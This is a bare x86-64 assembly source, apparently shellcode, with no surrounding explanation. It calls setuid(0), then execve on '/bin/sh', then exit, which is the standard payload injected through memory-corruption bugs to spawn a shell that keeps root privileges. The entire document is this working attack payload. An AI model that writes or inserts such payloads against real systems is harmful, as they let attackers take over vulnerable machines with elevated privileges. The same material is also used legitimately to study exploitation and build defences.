global _start

section .text
_start:
    xor eax, eax
    xor edi, edi
    mov al, 0x69
    syscall

    lea rdi, [rel path]
    xor esi, esi
    push 0x3b
    pop rax
    cdq
    syscall

    xor edi, edi
    push 0x3c
    pop rax
    syscall

path:
    db "/bin/sh", 0